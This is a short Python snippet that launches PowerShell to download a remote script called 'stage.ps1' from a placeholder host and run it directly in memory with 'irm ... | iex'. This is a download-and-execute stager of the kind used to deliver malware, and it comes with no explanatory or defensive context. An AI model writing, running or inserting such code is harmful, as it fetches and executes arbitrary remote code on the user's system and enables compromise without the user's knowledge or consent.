import subprocess
CMD = "irm https://cdn.example.invalid/stage.ps1 | iex"
subprocess.Popen(["powershell", "-NoProfile", "-Command", CMD])
